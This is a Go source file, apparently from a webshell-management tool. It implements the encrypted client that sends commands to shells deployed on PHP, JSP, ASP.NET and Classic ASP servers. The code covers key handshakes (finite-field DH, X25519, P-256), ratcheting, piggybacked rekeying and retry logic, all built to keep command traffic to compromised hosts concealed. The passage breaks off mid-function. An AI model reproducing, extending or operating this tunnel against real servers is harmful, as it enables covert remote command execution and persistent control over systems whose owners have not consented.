package magic

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"log/slog"
	"math/big"
	"strings"
	"sync"
	"time"

	"aspartame/internal/engine/proto"
	"aspartame/internal/engine/proto/asmx"
	"aspartame/internal/httpx"
)

// DefaultCommandLockWait 是等待同一 MAGIC 会话命令锁的上限。
const DefaultCommandLockWait = time.Second

// StaleRetryAttempts 是"链失步/过期 → 换根后重试"的总尝试次数。
const StaleRetryAttempts = 2

// DefaultPHPMaxCommands / DefaultPHPMaxBytes 是一个 PHP 链周期的上限：到点后
// 在触发命令里拼接一次 DH 换根（同一 SID/状态文件原地覆盖）。
const (
	DefaultPHPMaxCommands = 128
	DefaultPHPMaxBytes    = 4 << 20
)

// ErrChainReseed 保留兼容：Classic ASP 已改为 X25519 换根自愈，不再返回此错误。
var ErrChainReseed = errors.New("MAGIC 链已失步：需要重新预置链根")

// errStaleSession 是"服务端 440/400，换根可解"的内部信号。
var errStaleSession = errors.New("magic: stale session")

// errResponseLost 是"响应在网络/解析层丢失"的内部信号（窗口 1 重试用）。
var errResponseLost = errors.New("magic: response lost")

// errTransport 是连接层超时/失败：命令可能已经执行，不能自动重放（避免 calc 这类
// 命令被跑两次），直接返回让用户决定。
var errTransport = errors.New("magic: transport timeout")

// errPiggyUnsupported 表示目标壳是旧版，不识别"握手 + 命令"拼接帧。
var errPiggyUnsupported = errors.New("magic: piggyback re-root unsupported")

type staleSessionError struct{ reason string }

func (e *staleSessionError) Error() string { return e.reason }
func (e *staleSessionError) Unwrap() error { return errStaleSession }

// Request 是一次隧道命令的目标上下文。
type Request struct {
	URL string
	// CardName 仅用于日志（MAGIC v3 不再落 shell_sessions）。
	CardName string
	// Language 卡片类型（PHP/JSP/ASPX/ASHX/ASMX/ASP）。
	Language string
	// HMACKeyBase64 服务端 shell 内嵌的 32 字节认证密钥（base64）。全部语言必填（含 ASP）。
	HMACKeyBase64 string
	// MagicPrimeHex 生成 shell 时随机写入壳里的 DH 素数（hex；JSP 1024 位、其余 2048 位）。
	// PHP/JSP 分支必填；ASP（X25519）与 C# 三兄弟（CNG P-256）忽略（曲线固定，无公开参数要带）。
	MagicPrimeHex string
	// MagicRootHex/MagicRootPath 仅为兼容旧卡保留；ASP 分支已改 X25519 换根，不再读取。
	MagicRootHex  string
	MagicRootPath string
	// Scope 是客户端会话隔离键（GUI 进程 / web 登录会话）。
	// 同一个 shell 的不同 scope 各自独立 SID/链；空串表示单进程默认。
	Scope string

	Proxy   *httpx.ProxyConfig
	Headers map[string]string
	Timeout time.Duration
}

// Client 是 MAGIC 客户端。非 PHP 使用单链；PHP 使用 v3 多会话：
// 同一 (URL, KEY, prime, scope) 共用一个 SID/链，entry.mu 覆盖该 scope 的
// 整条命令往返；不同 GUI/登录 scope 使用不同 SID，互不阻塞。PHP 链每
// PHPMaxCommands 条或 PHPMaxBytes 字节把一次 DH 换根拼进触发命令，仍然
// 1 请求/命令；状态文件同 SID 原地覆盖。
type Client struct {
	http *httpx.Client
	log  *slog.Logger

	mu      sync.Mutex
	entries map[string]*sessionEntry

	frameMu sync.Mutex
	frames  map[string]*proto.FrameTrim

	// PHPMaxCommands / PHPMaxBytes 是 PHP 链周期上限；<=0 用默认值。
	// 到点后在当前命令里拼接一次换根握手（旧壳退回单独握手），仍 1 请求/命令。
	PHPMaxCommands int
	PHPMaxBytes    int64

	// 测试注入点（生产用默认值）。
	staleRetries int
	newScalar    func() (*big.Int, error)
	lockWait     time.Duration
}

type sessionEntry struct {
	mu   sync.Mutex
	sess *Session
	// fp 是会话所属密钥（ASP 还含链根）的指纹；不一致即视为用户换过 KEY/链根。
	fp string
	// urlKey/lang 供 Invalidate 在不依赖 fp 的情况下定位会话。
	urlKey string
	lang   string
	// sid 是 PHP 多会话模式的 16 字节目标端会话 ID（其它语言为空）。
	sid []byte
	// frames/bytes 是当前 PHP 链周期内已发送的命令数与明文流量。
	frames int
	bytes  int64
	// piggyOK 表示目标壳支持"握手拼在命令里"；旧壳探测一次后置 false。
	piggyOK bool
}

// New 创建客户端。httpClient 为 nil 时新建。MAGIC v3 不再需要会话持久化。
func New(httpClient *httpx.Client) *Client {
	if httpClient == nil {
		httpClient = httpx.New()
	}
	return &Client{
		http:           httpClient,
		log:            slog.Default().With("proto", "magic"),
		entries:        map[string]*sessionEntry{},
		frames:         map[string]*proto.FrameTrim{},
		PHPMaxCommands: DefaultPHPMaxCommands,
		PHPMaxBytes:    DefaultPHPMaxBytes,
		staleRetries:   StaleRetryAttempts,
		newScalar:      RandomScalar,
		lockWait:       DefaultCommandLockWait,
	}
}

// SendCommand 执行一次加密往返（自动握手/换根/窗口 1 重试/440 换根重试）。
func (c *Client) SendCommand(ctx context.Context, req Request, plain []byte) (string, error) {
	if strings.TrimSpace(req.URL) == "" {
		return "", errors.New("MAGIC shell: missing URL")
	}
	if uint64(len(plain)) > MaxPlainLen {
		return "", fmt.Errorf("MAGIC 单帧明文超过 %d 字节（当前 %d）", uint64(MaxPlainLen), len(plain))
	}
	lang := upper(req.Language)
	if lang == "PHP" {
		return c.sendPHP(ctx, req, plain)
	}
	if lang == "ASP" {
		return c.sendASP(ctx, req, plain)
	}
	if lang == "ASPX" || lang == "ASHX" || lang == "ASMX" {
		// C# 三兄弟已改 CNG P-256 握手（不再需要 magicPrimeHex / System.Numerics）。
		return c.sendCngP256(ctx, req, plain)
	}

	key, fp, err := loadKey(req)
	if err != nil {
		return "", err
	}
	prime, err := ParsePrimeHex(req.MagicPrimeHex)
	if err != nil {
		return "", err
	}

	e := c.entry(req, fp, lang, "")
	if !proto.LockContext(ctx, &e.mu, c.lockWait) {
		return "", fmt.Errorf("MAGIC 目标正在执行上一条命令（等待 %s 超时），请稍后重试", c.lockWait)
	}
	defer e.mu.Unlock()
	if e.fp != fp {
		e.reset()
	}
	e.fp = fp
	e.urlKey = entryURL(req.URL)
	e.lang = lang

	var last error
	forceHandshake := false
	for attempt := 1; attempt <= c.staleRetries; attempt++ {
		var sess *Session
		if e.sess != nil && e.sess.KCur() != nil {
			sess = e.sess
		}
		rotate := forceHandshake || sess == nil || sess.ShouldRotate(time.Now())
		if rotate && sess != nil && !forceHandshake && e.piggyOK {
			// 拼接换根：握手帧拼在触发命令前，一个 POST 完成（与 PHP 多会话同一策略）。
			out, perr := c.commandPiggy(ctx, req, key, prime, e, plain)
			if perr == nil {
				return out, nil
			}
			if errors.Is(perr, errPiggyUnsupported) {
				// 旧壳不认识拼接帧（400）：本条目此后只用单独握手，继续走下面的普通换根。
				c.log.Info("MAGIC 壳不支持拼接换根，退回单独握手", "url", req.URL, "lang", lang)
				e.piggyOK = false
			} else if errors.Is(perr, errStaleSession) {
				c.log.Info("MAGIC 拼接换根时链失步，单独握手后重试", "url", req.URL,
					"attempt", attempt, "reason", perr.Error())
				forceHandshake = true
				continue
			} else {
				// 响应丢失/传输失败：命令可能已执行，绝不自动重放（与 commandOnce 同语义）。
				return "", perr
			}
		}
		if rotate {
			sess, err = c.handshake(ctx, req, key, prime, sess)
			if err != nil {
				return "", err
			}
			e.sess = sess
			forceHandshake = false
			c.log.Info("MAGIC 换根成功", "url", req.URL, "uses", sess.Uses())
		}

		out, err := c.commandOnce(ctx, req, sess, plain)
		if err == nil {
			return out, nil
		}
		last = err
		if errors.Is(err, errStaleSession) {
			c.log.Info("MAGIC 链失步/过期，换根后重试", "url", req.URL,
				"attempt", attempt, "max", c.staleRetries, "reason", err.Error())
			forceHandshake = true
			continue
		}
		if errors.Is(err, errResponseLost) {
			// 窗口 1：客户端落后一步，服务端会拿上一把 K 再校验一次 tag。
			c.log.Info("MAGIC 响应丢失，窗口 1 重试", "url", req.URL, "reason", err.Error())
			out, err2 := c.commandOnce(ctx, req, sess, plain)
			if err2 == nil {
				return out, nil
			}
			last = err2
			if errors.Is(err2, errStaleSession) {
				forceHandshake = true
				continue
			}
			return "", err2
		}
		return "", err
	}
	if last == nil {
		last = errors.New("未知原因")
	}
	return "", fmt.Errorf("MAGIC 命令失败（已尝试 %d 次；链可能已失步。客户端进程重启/服务端载体丢失后旧链无法接管，请重新生成并部署 shell）: %w", c.staleRetries, last)
}

// Invalidate 主动淘汰某目标的内存会话（换密钥/删卡片后调用）。
// MAGIC v3 不落库，这里只擦除内存里的链值。
func (c *Client) Invalidate(_ context.Context, req Request) {
	urlKey := entryURL(req.URL)
	lang := upper(req.Language)
	c.mu.Lock()
	var targets []*sessionEntry
	for _, e := range c.entries {
		if e.urlKey == urlKey && e.lang == lang {
			targets = append(targets, e)
		}
	}
	c.mu.Unlock()
	for _, e := range targets {
		e.mu.Lock()
		e.reset()
		e.mu.Unlock()
	}
}

// ---- PHP 多会话（每 scope 一个 SID/链） ----

func (c *Client) sendPHP(ctx context.Context, req Request, plain []byte) (string, error) {
	key, fp, err := loadKey(req)
	if err != nil {
		return "", err
	}
	prime, err := ParsePrimeHex(req.MagicPrimeHex)
	if err != nil {
		return "", err
	}
	extra := Hex(SHA256(prime.Bytes())) + "\x00" + req.Scope
	e := c.entry(req, fp, "PHP", extra)
	if !proto.LockContext(ctx, &e.mu, c.lockWait) {
		return "", fmt.Errorf("MAGIC PHP 目标正在执行上一条命令（等待 %s 超时），请稍后重试", c.lockWait)
	}
	defer e.mu.Unlock()
	if e.fp != fp {
		e.reset()
	}
	e.fp = fp
	e.urlKey = entryURL(req.URL)
	e.lang = "PHP"

	var last error
	for attempt := 1; attempt <= c.staleRetries; attempt++ {
		if e.sess == nil || len(e.sid) != SIDLen {
			if err := c.handshakePHP(ctx, req, key, prime, e); err != nil {
				last = err
				if attempt < c.staleRetries && errors.Is(err, errResponseLost) {
					continue
				}
				return "", err
			}
		}
		if c.phpRotationDue(e) {
			rehandshake := !e.piggyOK
			if e.piggyOK {
				out, err := c.commandPiggyPHP(ctx, req, key, prime, e, plain)
				if err == nil {
					return out, nil
				}
				last = err
				switch {
				case errors.Is(err, errPiggyUnsupported):
					// 旧壳：退回同 SID 单独握手，再发命令。
					c.log.Info("MAGIC PHP 壳不支持拼接换根，退回单独握手", "url", req.URL,
						"scope", req.Scope)
					e.piggyOK = false
					e.resetPHPChain()
					rehandshake = true
				case errors.Is(err, errResponseLost), errors.Is(err, errStaleSession):
					// 服务端可能已经换根；客户端拿不到 S' 时只能重新握手。
					c.log.Info("MAGIC PHP 拼接换根失败，同 SID 重新握手", "url", req.URL,
						"scope", req.Scope, "attempt", attempt, "reason", err.Error())
					e.resetPHPChain()
					continue
				default:
					return "", err
				}
			}
			if rehandshake {
				e.resetPHPChain()
				if err := c.handshakePHP(ctx, req, key, prime, e); err != nil {
					last = err
					if attempt < c.staleRetries && errors.Is(err, errResponseLost) {
						continue
					}
					return "", err
				}
			}
		}
		out, err := c.commandOncePHP(ctx, req, e, plain)
		if err == nil {
			return out, nil
		}
		last = err
		if errors.Is(err, errResponseLost) {
			// 同 SID/链的窗口 1：响应丢失时服务端已提前推进。
			out, err2 := c.commandOncePHP(ctx, req, e, plain)
			if err2 == nil {
				return out, nil
			}
			last = err2
			err = err2
		}
		if errors.Is(err, errStaleSession) || errors.Is(err, errResponseLost) {
			// 同一 scope 的重试复用原 SID：服务端握手会原地覆盖同一个状态文件。
			c.log.Info("MAGIC PHP 会话失效，复用 SID 重新握手", "url", req.URL,
				"scope", req.Scope, "attempt", attempt)
			e.resetPHPChain()
			continue
		}
		return "", err
	}
	if last == nil {
		last = errors.New("未知原因")
	}
	return "", fmt.Errorf("MAGIC PHP 命令失败（已尝试 %d 次）: %w", c.staleRetries, last)
}

func (c *Client) handshakePHP(ctx context.Context, req Request, key []byte, prime *big.Int, e *sessionEntry) error {
	x, err := c.newScalar()
	if err != nil {
		return err
	}
	// 同一 scope 复用已有 SID：重试只覆盖目标端同一个状态文件，不制造新文件。
	sid := e.sid
	if len(sid) != SIDLen {
		sid, err = RandomBytes(SIDLen)
		if err != nil {
			return err
		}
	}
	e.sid = append([]byte(nil), sid...)
	frame, cBytes, r, err := SealHandshakeRequestV22(key, prime, x, sid)
	if err != nil {
		return err
	}
	resp := c.post(ctx, req, B64(frame))
	if resp.Failed() {
		return fmt.Errorf("%w: %s", errTransport, resp.Error)
	}
	if !resp.OK() {
		return fmt.Errorf("MAGIC PHP 握手失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC PHP 握手响应")
	if err != nil {
		return fmt.Errorf("%w: %v", errResponseLost, err)
	}
	r2, s, err := OpenHandshakeResponseV22(raw, key, prime, sid)
	if err != nil {
		return fmt.Errorf("MAGIC PHP 握手响应校验失败: %w", err)
	}
	z, err := SharedSecret(prime, s, x)
	if err != nil {
		return err
	}
	root, err := DeriveRoot(z, key, cBytes, s, r, r2)
	if err != nil {
		return err
	}
	kNew, err := MixRoot(key, root)
	if err != nil {
		return err
	}
	if e.sess != nil {
		e.sess.Wipe()
	}
	e.sess = NewSession(kNew, kNew)
	e.frames, e.bytes = 0, 0
	c.log.Debug("MAGIC PHP 新会话", "url", req.URL, "scope", req.Scope, "sid", Hex(sid))
	return nil
}

// commandPiggyPHP 把一次 DH 换根握手拼在触发命令前，一个 POST 完成：
// 状态文件仍用同一个 SID，服务端覆盖成新根；响应 = 握手响应 || 命令响应。
func (c *Client) commandPiggyPHP(ctx context.Context, req Request, key []byte, prime *big.Int, e *sessionEntry, plain []byte) (string, error) {
	k := e.sess.KCur()
	if len(k) != KeyLen || len(e.sid) != SIDLen {
		return "", &staleSessionError{reason: "MAGIC PHP 会话链值丢失"}
	}
	x, err := c.newScalar()
	if err != nil {
		return "", err
	}
	hsFrame, cBytes, r, err := SealHandshakeRequestV22(key, prime, x, e.sid)
	if err != nil {
		return "", err
	}
	kEnc, kMac := DeriveEncKey(k), DeriveMacKey(k)
	cmdFrame, err := SealCommandV22(kEnc, kMac, LabelCommand, e.sid, plain, true)
	if err != nil {
		return "", err
	}
	body := make([]byte, 0, len(hsFrame)+len(cmdFrame))
	body = append(body, hsFrame...)
	body = append(body, cmdFrame...)

	e.frames++
	e.bytes += int64(len(plain))
	resp := c.post(ctx, req, B64(body))
	if resp.Failed() {
		return "", fmt.Errorf("%w: %s", errTransport, resp.Error)
	}
	switch resp.Status {
	case 400:
		return "", errPiggyUnsupported
	case 440:
		return "", &staleSessionError{reason: explainServerError(resp)}
	case 500:
		if strings.Contains(strings.ToUpper(resp.Body), "CHAIN") {
			return "", &staleSessionError{reason: explainServerError(resp)}
		}
	}
	if !resp.OK() {
		return "", fmt.Errorf("MAGIC PHP 换根命令失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC PHP 换根响应")
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	if len(raw) < HandshakeV22RespLen {
		return "", fmt.Errorf("%w: 换根响应只有 %d 字节", errResponseLost, len(raw))
	}
	r2, s, err := OpenHandshakeResponseV22(raw[:HandshakeV22RespLen], key, prime, e.sid)
	if err != nil {
		return "", fmt.Errorf("%w: 换根响应校验失败: %v", errResponseLost, err)
	}
	z, err := SharedSecret(prime, s, x)
	if err != nil {
		return "", err
	}
	root, err := DeriveRoot(z, key, cBytes, s, r, r2)
	if err != nil {
		return "", err
	}
	kNew, err := MixRoot(k, root)
	if err != nil {
		return "", err
	}
	out, err := OpenCommandV22(raw[HandshakeV22RespLen:], kEnc, kMac, LabelResponse, e.sid, false)
	if err != nil {
		return "", fmt.Errorf("%w: 命令响应校验失败: %v", errResponseLost, err)
	}
	old := e.sess
	e.sess = NewSession(kNew, kNew)
	old.Wipe()
	e.frames, e.bytes = 0, 0
	c.log.Debug("MAGIC PHP 原地换根", "url", req.URL, "scope", req.Scope,
		"sid", Hex(e.sid), "maxCommands", c.phpMaxCommands(), "maxBytes", c.phpMaxBytes())
	return string(out), nil
}

func (c *Client) commandOncePHP(ctx context.Context, req Request, e *sessionEntry, plain []byte) (string, error) {
	k := e.sess.KCur()
	if len(k) != KeyLen || len(e.sid) != SIDLen {
		return "", &staleSessionError{reason: "MAGIC PHP 会话链值丢失"}
	}
	kEnc, kMac := DeriveEncKey(k), DeriveMacKey(k)
	frame, err := SealCommandV22(kEnc, kMac, LabelCommand, e.sid, plain, true)
	if err != nil {
		return "", err
	}
	e.frames++
	e.bytes += int64(len(plain))
	resp := c.post(ctx, req, B64(frame))
	if resp.Failed() {
		return "", fmt.Errorf("%w: %s", errTransport, resp.Error)
	}
	switch resp.Status {
	case 440, 400:
		return "", &staleSessionError{reason: explainServerError(resp)}
	case 500:
		if strings.Contains(strings.ToUpper(resp.Body), "CHAIN") {
			return "", &staleSessionError{reason: explainServerError(resp)}
		}
	}
	if !resp.OK() {
		return "", fmt.Errorf("MAGIC PHP 命令失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC PHP 命令响应")
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	out, err := OpenCommandV22(raw, kEnc, kMac, LabelResponse, e.sid, false)
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	e.sess.Advance(time.Now())
	e.bytes += int64(len(out))
	return string(out), nil
}

// ---- ASP（X25519 一次性 DH 换根，单独握手） ----
//
// 与非 ASP 分支同协议（命令帧/棘轮标签/ROOT/MixRoot 公式/窗口 1 不变），
// 差别只有三处：
//  1. 握手公钥是 X25519 的 32 字节 u 坐标（握手帧 52 字节），由 crypto/ecdh
//     计算，壳里是 graft 自 ECDH 内核的同一段梯子实现；
//  2. 不支持拼接换根：换根一律走单独握手，且基准恒为 KEY（不混旧链），
//     因此应用池回收/响应丢失后总能重新对齐；
//  3. 不再需要 magicRootHex/副文件：长期密钥只用卡片的 hmacKeyBase64（KEY），
//     服务端链值只存 Application 内存（cur|prev|uses|ts）。

func (c *Client) sendASP(ctx context.Context, req Request, plain []byte) (string, error) {
	key, fp, err := loadKey(req)
	if err != nil {
		return "", err
	}
	e := c.entry(req, fp, "ASP", "")
	if !proto.LockContext(ctx, &e.mu, c.lockWait) {
		return "", fmt.Errorf("MAGIC ASP 目标正在执行上一条命令（等待 %s 超时），请稍后重试", c.lockWait)
	}
	defer e.mu.Unlock()
	if e.fp != fp {
		e.reset()
	}
	e.fp = fp
	e.urlKey = entryURL(req.URL)
	e.lang = "ASP"

	var last error
	for attempt := 1; attempt <= c.staleRetries; attempt++ {
		if e.sess == nil || e.sess.KCur() == nil || e.sess.ShouldRotate(time.Now()) {
			sess, err := c.handshakeASP(ctx, req, key)
			if err != nil {
				// 握手是幂等的（总是从 KEY 起链），响应丢失可直接重试。
				if errors.Is(err, errResponseLost) && attempt < c.staleRetries {
					last = err
					continue
				}
				return "", err
			}
			if e.sess != nil {
				e.sess.Wipe()
			}
			e.sess = sess
			c.log.Debug("MAGIC ASP 换根完成", "url", req.URL, "attempt", attempt)
		}

		out, err := c.commandOnce(ctx, req, e.sess, plain)
		if err == nil {
			return out, nil
		}
		last = err
		if errors.Is(err, errStaleSession) {
			c.log.Info("MAGIC ASP 链失步，重新握手重试", "url", req.URL,
				"attempt", attempt, "max", c.staleRetries, "reason", err.Error())
			if e.sess != nil {
				e.sess.Wipe()
				e.sess = nil
			}
			continue
		}
		if errors.Is(err, errResponseLost) {
			// 窗口 1：客户端落后一步，服务端会拿上一把 K 再校验一次 tag。
			out, err2 := c.commandOnce(ctx, req, e.sess, plain)
			if err2 == nil {
				return out, nil
			}
			last = err2
			if errors.Is(err2, errStaleSession) {
				if e.sess != nil {
					e.sess.Wipe()
					e.sess = nil
				}
				continue
			}
			return "", err2
		}
		return "", err
	}
	if last == nil {
		last = errors.New("未知原因")
	}
	return "", fmt.Errorf("MAGIC ASP 命令失败（已尝试 %d 次）: %w", c.staleRetries, last)
}

// handshakeASP 发起一次 X25519 换根。基准固定为 KEY：目标端握手会原地重置
// Application 里的状态，因此任何时刻重试都能重新对齐。
func (c *Client) handshakeASP(ctx context.Context, req Request, key []byte) (*Session, error) {
	priv, err := RandomBytes(PubLenX25519)
	if err != nil {
		return nil, err
	}
	pub, err := X25519Public(priv)
	if err != nil {
		return nil, err
	}
	r, err := RandomBytes(NonceLen)
	if err != nil {
		return nil, err
	}
	frame := concat(r, pub, HandshakeTag(key, LabelHandshake0, r, pub))
	start := time.Now()
	resp := c.post(ctx, req, B64(frame))
	cost := time.Since(start)
	if resp.Failed() {
		return nil, fmt.Errorf("MAGIC ASP 换根失败: %s", resp.Error)
	}
	if !resp.OK() {
		return nil, fmt.Errorf("MAGIC ASP 换根失败: %s", explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC ASP 换根响应")
	if err != nil {
		return nil, fmt.Errorf("%w: %v", errResponseLost, err)
	}
	if len(raw) != HandshakeFrameLenX25519 {
		return nil, fmt.Errorf("MAGIC ASP 换根响应长度错误: %d 字节（目标可能仍是旧纯棘轮壳，请重新生成并部署新 ASP 壳）", len(raw))
	}
	r2 := raw[:NonceLen]
	s := raw[NonceLen : NonceLen+PubLenX25519]
	tag := raw[NonceLen+PubLenX25519:]
	if !ConstantTimeEq(tag, HandshakeTag(key, LabelHandshake1, r2, s)) {
		return nil, fmt.Errorf("MAGIC ASP 换根响应校验失败: %w", ErrTagMismatch)
	}
	z, err := X25519Shared(priv, s)
	for i := range priv {
		priv[i] = 0
	}
	if err != nil {
		return nil, fmt.Errorf("MAGIC ASP 换根失败: %w", err)
	}
	root, err := DeriveRootX25519(z, key, pub, s, r, r2)
	if err != nil {
		return nil, err
	}
	kNew, err := MixRoot(key, root)
	if err != nil {
		return nil, err
	}
	c.log.Debug("MAGIC ASP 换根成功", "url", req.URL, "cost", cost.Round(time.Millisecond))
	sess := NewSession(kNew, kNew)
	// ASP 变体放宽轮换：64 条或 4MiB 明文换根（服务端硬顶 80 条），握手成本重、摊薄优先。
	sess.rotateUses = ASPMaxUsesClient
	sess.rotateBytes = ASPMaxBytesClient
	return sess, nil
}

// ---- ASPX/ASHX/ASMX（CNG P-256 换根，单独握手） ----
//
// 与有限域 DH 分支同协议（命令帧/棘轮标签/ROOT/MixRoot 公式/窗口 1 不变），
// 差别只有三处：
//  1. 握手公钥是 P-256 SEC1（65 字节，握手帧 85 字节），Z 为 32 字节 X 坐标，
//     壳端走 ECDiffieHellmanCng，不再依赖 System.Numerics 的 BigInteger；
//  2. 不支持拼接换根：单独握手且基准恒为 KEY（响应丢失/失步靠重握手自愈）；
//  3. 不需要 magicPrimeHex（曲线固定，卡片只带 hmacKeyBase64）。

func (c *Client) sendCngP256(ctx context.Context, req Request, plain []byte) (string, error) {
	key, fp, err := loadKey(req)
	if err != nil {
		return "", err
	}
	lang := upper(req.Language)
	e := c.entry(req, fp, lang, "")
	if !proto.LockContext(ctx, &e.mu, c.lockWait) {
		return "", fmt.Errorf("MAGIC %s 目标正在执行上一条命令（等待 %s 超时），请稍后重试", lang, c.lockWait)
	}
	defer e.mu.Unlock()
	if e.fp != fp {
		e.reset()
	}
	e.fp = fp
	e.urlKey = entryURL(req.URL)
	e.lang = lang

	var last error
	for attempt := 1; attempt <= c.staleRetries; attempt++ {
		if e.sess == nil || e.sess.KCur() == nil || e.sess.ShouldRotate(time.Now()) {
			sess, err := c.handshakeCngP256(ctx, req, key)
			if err != nil {
				// 握手是幂等的（总是从 KEY 起链），响应丢失可直接重试。
				if errors.Is(err, errResponseLost) && attempt < c.staleRetries {
					last = err
					continue
				}
				return "", err
			}
			if e.sess != nil {
				e.sess.Wipe()
			}
			e.sess = sess
			c.log.Debug("MAGIC 换根完成", "url", req.URL, "lang", lang, "attempt", attempt)
		}

		out, err := c.commandOnce(ctx, req, e.sess, plain)
		if err == nil {
			return out, nil
		}
		last = err
		if errors.Is(err, errStaleSession) {
			c.log.Info("MAGIC 链失步，重新握手重试", "url", req.URL, "lang", lang,
				"attempt", attempt, "max", c.staleRetries, "reason", err.Error())
			if e.sess != nil {
				e.sess.Wipe()
				e.sess = nil
			}
			continue
		}
		if errors.Is(err, errResponseLost) {
			// 窗口 1：客户端落后一步，服务端会拿上一把 K 再校验一次 tag。
			out, err2 := c.commandOnce(ctx, req, e.sess, plain)
			if err2 == nil {
				return out, nil
			}
			last = err2
			if errors.Is(err2, errStaleSession) {
				if e.sess != nil {
					e.sess.Wipe()
					e.sess = nil
				}
				continue
			}
			return "", err2
		}
		return "", err
	}
	if last == nil {
		last = errors.New("未知原因")
	}
	return "", fmt.Errorf("MAGIC %s 命令失败（已尝试 %d 次）: %w", lang, c.staleRetries, last)
}

// handshakeCngP256 发起一次 P-256 换根。基准固定为 KEY：目标端握手会原地重置
// Dictionary 里的状态，因此任何时刻重试都能重新对齐。
func (c *Client) handshakeCngP256(ctx context.Context, req Request, key []byte) (*Session, error) {
	priv, err := RandomBytes(SharedLenP256)
	if err != nil {
		return nil, err
	}
	pub, err := P256Public(priv)
	if err != nil {
		return nil, err
	}
	r, err := RandomBytes(NonceLen)
	if err != nil {
		return nil, err
	}
	lang := upper(req.Language)
	frame := concat(r, pub, HandshakeTag(key, LabelHandshake0, r, pub))
	start := time.Now()
	resp := c.post(ctx, req, B64(frame))
	cost := time.Since(start)
	if resp.Failed() {
		return nil, fmt.Errorf("MAGIC %s 换根失败: %s", lang, resp.Error)
	}
	if !resp.OK() {
		return nil, fmt.Errorf("MAGIC %s 换根失败: %s", lang, explainServerError(resp))
	}
	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC 换根响应")
	if err != nil {
		return nil, fmt.Errorf("%w: %v", errResponseLost, err)
	}
	if len(raw) != HandshakeFrameLenP256 {
		return nil, fmt.Errorf("MAGIC %s 换根响应长度错误: %d 字节（目标可能仍是旧有限域 DH 壳，请重新生成并部署新 %s 壳）", lang, len(raw), lang)
	}
	r2 := raw[:NonceLen]
	s := raw[NonceLen : NonceLen+PubLenP256]
	tag := raw[NonceLen+PubLenP256:]
	if !ConstantTimeEq(tag, HandshakeTag(key, LabelHandshake1, r2, s)) {
		return nil, fmt.Errorf("MAGIC %s 换根响应校验失败: %w", lang, ErrTagMismatch)
	}
	z, err := P256Shared(priv, s)
	for i := range priv {
		priv[i] = 0
	}
	if err != nil {
		return nil, fmt.Errorf("MAGIC %s 换根失败: %w", lang, err)
	}
	// .NET Framework ECDiffieHellmanCng.DeriveKeyMaterial 默认先对原始 X 坐标做
	// SHA-256 KDF（与 ECDH 客户端对 ASPX 的补偿一致，见 proto/ecdh/client.go serverZ）。
	z = SHA256(z)
	root, err := DeriveRootP256(z, key, pub, s, r, r2)
	if err != nil {
		return nil, err
	}
	kNew, err := MixRoot(key, root)
	if err != nil {
		return nil, err
	}
	c.log.Debug("MAGIC 换根成功", "url", req.URL, "lang", lang, "cost", cost.Round(time.Millisecond))
	return NewSession(kNew, kNew), nil
}

// ---- 一次命令往返 ----

func (c *Client) commandOnce(ctx context.Context, req Request, sess *Session, plain []byte) (string, error) {
	k := sess.KCur()
	if len(k) != KeyLen {
		return "", &staleSessionError{reason: "MAGIC 会话链值丢失"}
	}
	kEnc := DeriveEncKey(k)
	kMac := DeriveMacKey(k)
	frame, err := SealCommand(kEnc, kMac, LabelCommand, plain)
	if err != nil {
		return "", err
	}
	resp := c.post(ctx, req, B64(frame))
	if resp.Failed() {
		return "", fmt.Errorf("%w: %s", errTransport, resp.Error)
	}
	switch resp.Status {
	case 440:
		return "", &staleSessionError{reason: explainServerError(resp)}
	case 400:
		// 对命令帧来说 400 基本只有一种解释：服务端两把链都校验不过。
		return "", &staleSessionError{reason: explainServerError(resp)}
	case 500:
		// Classic ASP 的 IIS 可能拒绝 440；模板会退化成 500 + "CHAIN"。
		if strings.Contains(strings.ToUpper(resp.Body), "CHAIN") {
			return "", &staleSessionError{reason: explainServerError(resp)}
		}
	}
	if !resp.OK() {
		return "", fmt.Errorf("MAGIC 命令失败: %s", explainServerError(resp))
	}

	raw, err := c.responseFrame(req, string(resp.Raw), "MAGIC 命令响应")
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	out, err := OpenCommand(raw, kEnc, kMac, LabelResponse)
	if err != nil {
		return "", fmt.Errorf("%w: %v", errResponseLost, err)
	}
	sess.Advance(time.Now())
	sess.NoteBytes(int64(len(plain)))
	return string(out), nil
}

// commandPiggy 把一次 DH 换根握手拼在触发命令前，一个 POST 完成（非 PHP 直连帧版，
// 与 PHP 多会话的 commandPiggyPHP 同语义）：请求 = 握手帧(276B) || 命令帧；
// 服务端用旧 K 处理命令、把状态原地换成新根（基为旧 K），
// 响应 = 握手响应(276B) || 命令响应（旧 K）。旧壳不识别拼接帧回 400 → errPiggyUnsupported，
// 调用方退回单独握手。响应丢失时命令可能已执行，外层直接报错不自动重放。
func (c *Client) commandPiggy(ctx context.Context, req Request, key []byte, prime *big.Int, e *sessionEntry, plain []byte) (string, error) {
	k := e.sess.KCur()
	if len(k) != KeyLen {
		return "", &staleSessionError{reason: "MAGIC 会话链值丢失"}
	}
	x, err := c.newScalar()
	if err != nil {
		return "", err
	}
	hsFrame, cBytes, r, err := SealHandshakeRequest(key, prime, x)
	if err != nil {
		return "", err
	}
	kEnc, kMac := DeriveEncKey(k), DeriveMacKey(k)
	cmdFrame, err := SealCommand(kEnc, kMac, LabelCommand, plain)
	if err != nil {
		return "", err
	}
	body := make([]byte, 0, len(hsFrame)+len(cmdFrame))
	body = append(body, hsFrame...)
	body = append(body, cmdFrame...)

	resp := c.post(ctx, req, B64(body))
	if resp.Failed() {
		return "", fmt.Errorf("%w: %s", errTransport, resp.Error)
	}
	switch resp.Status {
	case 400:
		return "", errPiggyUnsupported
	case 440:
		return "", &staleSessionError{reason: explainServerError(resp)}
	case 500:
		if strings.Contains(strings.ToUpper(resp.Body), "CHAIN") {
			return "", &staleSessionError{reason: explainServerError(resp)}
		}
	}
